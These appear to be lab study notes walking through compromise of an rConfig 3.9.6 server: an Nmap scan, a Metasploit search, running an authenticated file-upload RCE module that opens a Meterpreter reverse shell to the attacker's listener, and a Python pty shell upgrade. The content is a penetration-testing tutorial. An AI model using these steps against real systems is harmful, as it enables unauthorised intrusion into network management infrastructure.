
- Over `70%` of websites (webservers) run on a Unix-based system.

### Gaining a Shell through attacking a Vulnerable Application

1. As in most engagements, we will start with an initial enumeration of the system using `Nmap`.

```shell-session
Kage2519@htb[/htb]$ nmap -sC -sV 10.129.201.101

Starting Nmap 7.91 ( https://nmap.org ) at 2021-09-27 09:09 EDT
Nmap scan report for 10.129.201.101
Host is up (0.11s latency).
Not shown: 994 closed ports
PORT     STATE SERVICE  VERSION
21/tcp   open  ftp      vsftpd 2.0.8 or later
22/tcp   open  ssh      OpenSSH 7.4 (protocol 2.0)
| ssh-hostkey: 
|   2048 2d:b2:23:75:87:57:b9:d2:dc:88:b9:f4:c1:9e:36:2a (RSA)
|   256 c4:88:20:b0:22:2b:66:d0:8e:9d:2f:e5:dd:32:71:b1 (ECDSA)
|_  256 e3:2a:ec:f0:e4:12:fc:da:cf:76:d5:43:17:30:23:27 (ED25519)
80/tcp   open  http     Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/7.2.34)
|_http-server-header: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.2.34
|_http-title: Did not follow redirect to https://10.129.201.101/
111/tcp  open  rpcbind  2-4 (RPC #100000)
| rpcinfo: 
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  3,4          111/tcp6  rpcbind
|_  100000  3,4          111/udp6  rpcbind
443/tcp  open  ssl/http Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/7.2.34)
|_http-server-header: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.2.34
|_http-title: Site doesn't have a title (text/html; charset=UTF-8).
| ssl-cert: Subject: commonName=localhost.localdomain/organizationName=SomeOrganization/stateOrProvinceName=SomeState/countryName=--
| Not valid before: 2021-09-24T19:29:26
|_Not valid after:  2022-09-24T19:29:26
|_ssl-date: TLS randomness does not represent time
3306/tcp open  mysql    MySQL (unauthorized)
```

2. `What information could we gather from the output?`
	- Considering we can see the system is listening on ports 80 (`HTTP`), 443 (`HTTPS`), 3306 (`MySQL`), and 21 (`FTP`), it may be safe to assume that this is a web server hosting a web application.
	- We can also see some version numbers revealed associated with the web stack (`Apache 2.4.6` and `PHP 7.2.34` ) and the distribution of Linux running on the system (`CentOS`).
	- Before deciding on a direction to research further (dive down a rabbit hole), we should also try navigating to the IP address through a web browser to discover the hosted application if possible.
	- Navigating to the website gives us a `rConfig Management Tool` being used by developers to automate the process of configuring network appliances.
	- `rConfig Management` tool if compromised could be used to pivot onto critical network devices that switch & route packets across the network.
3. `Discovering a vulnerability in rCongig`

	- We first try and find the `rConfig Management` tool version in use. In this case it is `3.9.6`. 
	- Then we go ahead and find any related `CVEs`, `publicly available exploits` and `proof of concepts(PoCs)`. 
	- We can also leverage Metasploit's search functionality to see if any exploit modules can get us a shell session to the target.

```shell-session
msf6 > search rconfig

Matching Modules
================

   #  Name                                             Disclosure Date  Rank       Check  Description
   -  ----                                             ---------------  ----       -----  -----------
   0  exploit/multi/http/solr_velocity_rce             2019-10-29       excellent  Yes    Apache Solr Remote Code Execution via Velocity Template
   1  auxiliary/gather/nuuo_cms_file_download          2018-10-11       normal     No     Nuuo Central Management Server Authenticated Arbitrary File Download
   2  exploit/linux/http/rconfig_ajaxarchivefiles_rce  2020-03-11       good       Yes    Rconfig 3.x Chained Remote Code Execution
   3  exploit/unix/webapp/rconfig_install_cmd_exec     2019-10-28       excellent  Yes    rConfig install Command Execution
```

- It's useful to know that Rapid 7 keeps code for exploit modules in their [repos on github](https://github.com/rapid7/metasploit-framework/tree/master/modules/exploits).
- We could do an even more specific search using a search engine: `rConfig 3.9.6 exploit metasploit github`.
- This search will point us to the source code for an exploit module called `rconfig_vendors_auth_file_upload_rce.rb`.
- If this exploit did not show up in the MSF search, we can copy the code from this repo onto our local attack box and save it in the directory that our local install of MSF is referencing.
- To do this we can use the following command `locate exploits`.
- We want to look for directories in the output associated with Metasploit Framework - `/usr/share/metasploit-framework/modules/exploits`.
- We can copy the code into a file and save it in `/usr/share/metasploit-framework/modules/exploits/linux/http`.
- If we copy it into a file on our local system, make sure the file has `.rb` as the extension.

4. `Using the rConfig Exploit and Gaining a Shell`

	- In msfconsole, we can manually load the exploit using the command: 
```shell-session
msf6 > use exploit/linux/http/rconfig_vendors_auth_file_upload_rce
```

- Execute the exploit 
```shell-session
msf6 exploit(linux/http/rconfig_vendors_auth_file_upload_rce) > exploit

[*] Started reverse TCP handler on 10.10.14.111:4444 
[*] Running automatic check ("set AutoCheck false" to disable)
[+] 3.9.6 of rConfig found !
[+] The target appears to be vulnerable. Vulnerable version of rConfig found !
[+] We successfully logged in !
[*] Uploading file 'olxapybdo.php' containing the payload...
[*] Triggering the payload ...
[*] Sending stage (39282 bytes) to 10.129.201.101
[+] Deleted olxapybdo.php
[*] Meterpreter session 1 opened (10.10.14.111:4444 -> 10.129.201.101:38860) at 2021-09-27 13:49:34 -0400

meterpreter > dir
Listing: /home/rconfig/www/images/vendor
========================================

Mode              Size  Type  Last modified              Name
----              ----  ----  -------------              ----
100644/rw-r--r--  673   fil   2020-09-03 05:49:58 -0400  ajax-loader.gif
100644/rw-r--r--  1027  fil   2020-09-03 05:49:58 -0400  cisco.jpg
100644/rw-r--r--  1017  fil   2020-09-03 05:49:58 -0400  juniper.jpg
```

- We can see from the steps outlined in the exploitation process that this exploit:

	- Checks for the vulnerable version of rConfig
	- Authenticates with the rConfig web login
	- Uploads a PHP-based payload for a reverse shell connection
	- Deletes the payload
	- Leaves us with a Meterpreter shell session

- We can drop into a system shell (`shell`) to gain access to the target system as if we were logged in and open a terminal.

---


### Spawning a TTY shell with Python

- When we drop into the system shell, we notice that no prompt is present, yet we can still issue some system commands. This is a shell typically referred to as a `non-tty shell`.
- These shells have limited functionality and can often prevent our use of essential commands like `su` (`switch user`) and `sudo` (`super user do`), which we will likely need if we seek to escalate privileges.
- This happened because the payload was executed on the target by the apache user.
- To remedy this, we can manually spawn a TTY shell using Python if it is present on the system.
- We can always check for Python's presence on Linux systems by typing the command: `which python`.

##### Interactive Python

- To spawn the TTY shell session using Python, we type the following command: 
```shell-session
python -c 'import pty; pty.spawn("/bin/sh")' 
```

- This command uses python to import the [pty module](https://docs.python.org/3/library/pty.html)
- It then uses the `pty.spawn` function to execute the `bourne shell binary` (`/bin/sh`).
- We now have a prompt (`sh-4.2$`) and access to more system commands to move about the system as we please.